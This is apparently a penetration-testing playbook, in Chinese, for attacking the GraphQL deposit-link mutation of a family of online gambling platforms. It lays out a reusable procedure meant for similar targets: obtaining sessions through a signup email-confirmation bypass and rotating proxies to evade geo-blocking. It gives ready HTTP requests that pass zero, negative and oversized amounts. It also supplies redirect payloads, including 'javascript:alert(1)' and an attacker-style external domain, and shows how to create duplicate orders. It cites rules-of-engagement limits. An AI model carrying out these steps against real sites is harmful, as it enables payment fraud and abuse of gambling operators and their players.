# GFR 系博彩 GraphQL generateDepositLink 玩家会话零业务防护（金额/redirectUrls/幂等三面均缺）

> 目标形态：GFR 系博彩平台（E_GFR_* 错误码族）主子图 `POST /graphql`。同类目标先套此流程再按实际 schema 调整。

## 前置条件
1. **有效玩家 PASETO 会话**：Cookie `paseto=v2.local.<约401字符>` + `auth-token=<uuid>`。
   - 自建：走注册链绕邮箱确认直发会话（见 kb#515 `gfr-casino-rest-signup-paseto-email-confirm-bypass-graphql-a`）。
   - 新注册账号 requisites 全空、无邮箱确认、无 KYC 即可调用本 mutation——这就是漏洞的一部分（业务前置为零）。
2. **出口地区门禁**：出口 IP 需在目标允许地区，geo 拦截表现为 403/55B、逐请求间歇出现 → 换允许地区代理出口并逐请求重试。
3. **会话载体**：/graphql 主子图消费 **Cookie paseto**（区别：/graphql-federation 子图只认 X-Paseto header，别混）。

## 同轮门禁（先跑绿，排除 WAF/网关伪造响应）
| 请求 | 判据 |
|---|---|
| GET /api/healthz | 200 body≈ok |
| POST /graphql `{"query":"{__typename}"}` | 200 |
| POST /graphql 随机字段查询 | 400 Cannot query field（schema 真解析） |
| 匿名 POST /graphql `{depositMethods{__typename}}` | 401/168B cat=security |
| 会话同请求 | 200/63B（会话真实过鉴权守卫） |

## 取真实 paymentMethodId
```graphql
query PaymentMethods {
  depositMethods {
    depositMethods {
      id title systemName enabled type
      settings { minAmount { value currencyCode } status maxAmount { value currencyCode } }
    }
  }
}
```
实测该站唯一充值方式 `id="payment_method:s2p"`，enabled=true，minAmount 0.00 EUR，maxAmount 9223372036854775807.00（int64 上限、无风控上限）。

## 漏洞本体

### 1) 金额零防护（零/负/超额/亚分均过）
```
POST /graphql HTTP/1.1
Host: <target>
Content-Type: application/json
Cookie: paseto=<会话>; auth-token=<uuid>

{"query":"mutation{generateDepositLink(deposit:{amount:\"<AMOUNT>\",paymentMethodId:\"payment_method:s2p\"}){url}}"}
```
实测矩阵（均 200 并返回真实 PSP 收银链接）：
| amount | 结果 |
|---|---|
| `"0"` | 200 产出链接 |
| `"-1"` | 200 产出链接 |
| `"-0.01"` | 200 产出链接 |
| `"999999999"` | 200 产出链接 |
| `"0.001"` | 200 产出链接 |
| `"0.000000001"` | 500 `{"errors":[{"message":"bcmul(): Argument #1 ($num1) is not well-formed"...}]}`（落 PHP 解析层，非业务校验） |

对照——paymentMethodId 有服务端校验：
- `payment_method:zz_forged_xxx` → 400 `Payment method with "..." not exists.`
- 空 → 400 `Please enter payment method / ... not exists.`
→ 说明缺的不是全部校验，而是**金额正数性/区间/余额充足性**专项缺失。

### 2) redirectUrls 域白名单缺失（redirectBackUrl 逐字回显进链接）
amount:"0.01" 基础上追加 redirect 字段：
- `redirectSuccessUrl:"https://evil.example/"` → 200，但链接内 partnerReference 不变（该字段不进 partnerReference）
- `redirectSuccessUrl:"javascript:alert(1)"` → 200，无 scheme 校验
- **单变量定位：仅 `redirectBackUrl:"https://backtest.example/b"` → 200，链接内 `partnerReference=backtest.example`（逐字回显）**
- 四字段（Success/Fail/Progress/Back）全指向外域 → `partnerReference=外域`
→ 结论：生成链接的 partnerReference 由 **redirectBackUrl** 承载，服务端不做域白名单，可直接写成任意外部域。

### 3) 订单不幂等
同参数连续 3 次 → 3 次 200/223B，mc 订单引用各不相同（`mc<8hex>-<uuid>` 每次新建未支付订单）。

## 命中判据
返回形态：
```json
{"data":{"generateDepositLink":{"url":"https://pf-west<N>.<psp-checkout-host>/player/profile-cashier/mc<8hex>-<uuid>?userLang=en&...&partnerReference=<redirectBackUrl 域或原站域>"}}}
```
（url host 是签发出来的第三方 PSP 收银域——**RoE 通常禁止请求该域，止步于取站内侧响应**，不做真实充值。）
- 金额面命中：amount 为 0/负数/超额（>maxAmount 或 maxAmount=0.00 通道）仍 200 + 真实链接。
- redirect 面命中：partnerReference 逐字回显外部域。

## 失败时的常见原因
- 401/168B cat=security：会话无效，或会话没走 Cookie paseto（该子图不认 X-Paseto header）。
- 403/55B：geo 门禁，换允许地区出口逐请求重试。
- 400 `Payment method ... not exists`：paymentMethodId 过期/站点改版 → 先跑上面的 PaymentMethods 查询取真实 id。
- 500 `bcmul()`：amount 亚分位数过长（如 1e-9），落 PHP 解析层 → 改常规小数即可复现业务面无校验。

## 纪律
全程只取站内侧响应；不请求第三方 PSP 收银域；不做真实充值；两轮独立执行可互为复现性证明。